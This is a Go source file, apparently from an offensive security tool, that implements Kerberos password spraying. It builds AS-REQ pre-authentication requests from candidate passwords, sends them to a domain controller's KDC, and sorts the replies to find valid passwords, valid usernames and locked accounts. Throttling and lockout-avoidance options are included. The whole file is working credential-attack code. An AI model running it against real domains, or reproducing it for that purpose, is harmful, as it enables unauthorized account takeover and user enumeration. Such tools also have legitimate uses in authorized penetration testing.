package attack

import (
	"time"

	"github.com/fecailabs/hark/internal/engine"
	"github.com/fecailabs/hark/internal/kcrypto"
	"github.com/fecailabs/hark/internal/kdc"
	"github.com/fecailabs/hark/internal/krb"
)

type Options struct {
	Address     string
	Realm       string
	EType       int
	Salt        string
	Timeout     time.Duration
	Concurrency int
	Delay       time.Duration
	Safe        int
	Continue    bool
}

func (o Options) etype() int {
	if o.EType == 0 {
		return krb.ETypeRC4HMAC
	}
	return o.EType
}

func (o Options) salt(user string) string {
	if o.Salt != "" {
		return o.Salt
	}
	return o.Realm + user
}

type Target struct {
	User      string
	Passwords []string
}

type Outcome struct {
	User      string
	Password  string
	Success   bool
	ValidUser bool
	Locked    bool
	Unknown   bool
	Code      int
	Err       error
}

type prober func(user, password string) Outcome

func Run(o Options, targets []Target, handle func(Outcome)) {
	runWith(o, targets, func(user, password string) Outcome {
		return attempt(o, user, password)
	}, handle)
}

func runWith(o Options, targets []Target, probe prober, handle func(Outcome)) {
	engine.Run(targets, o.Concurrency, 0, func(t Target) {
		failures := 0
		for i, password := range t.Passwords {
			out := probe(t.User, password)
			handle(out)
			if out.Err == nil {
				if out.Success && !o.Continue {
					return
				}
				if out.Locked || out.Unknown {
					return
				}
				failures++
				if o.Safe > 0 && failures >= o.Safe {
					return
				}
			}
			if o.Delay > 0 && i < len(t.Passwords)-1 {
				time.Sleep(o.Delay)
			}
		}
	})
}

func attempt(o Options, user, password string) Outcome {
	etype := o.etype()
	key, err := kcrypto.DeriveKey(etype, password, o.salt(user))
	if err != nil {
		return Outcome{User: user, Password: password, Err: err}
	}
	pa, err := kcrypto.PreAuthTimestamp(etype, key, time.Now().UTC())
	if err != nil {
		return Outcome{User: user, Password: password, Err: err}
	}
	req := krb.ASReq{
		Realm:    o.Realm,
		Username: user,
		ETypes:   []int{etype},
		Nonce:    engine.Nonce(),
		PAData:   [][]byte{krb.PAData(krb.PADataEncTimestamp, pa)},
	}
	resp, err := kdc.Send(o.Address, o.Timeout, req.Encode())
	if err != nil {
		return Outcome{User: user, Password: password, Err: err}
	}
	reply, err := krb.ParseReply(resp)
	if err != nil {
		return Outcome{User: user, Password: password, Err: err}
	}
	return classify(user, password, reply)
}

func classify(user, password string, reply krb.Reply) Outcome {
	o := Outcome{User: user, Password: password}
	if reply.IsASRep {
		o.Success = true
		o.ValidUser = true
		return o
	}
	o.Code = reply.ErrorCode
	switch reply.ErrorCode {
	case krb.ErrPreAuthFailed, krb.ErrPreAuthRequired:
		o.ValidUser = true
	case krb.ErrClientRevoked:
		o.ValidUser = true
		o.Locked = true
	case krb.ErrPrincipalUnknown:
		o.Unknown = true
	}
	return o
}
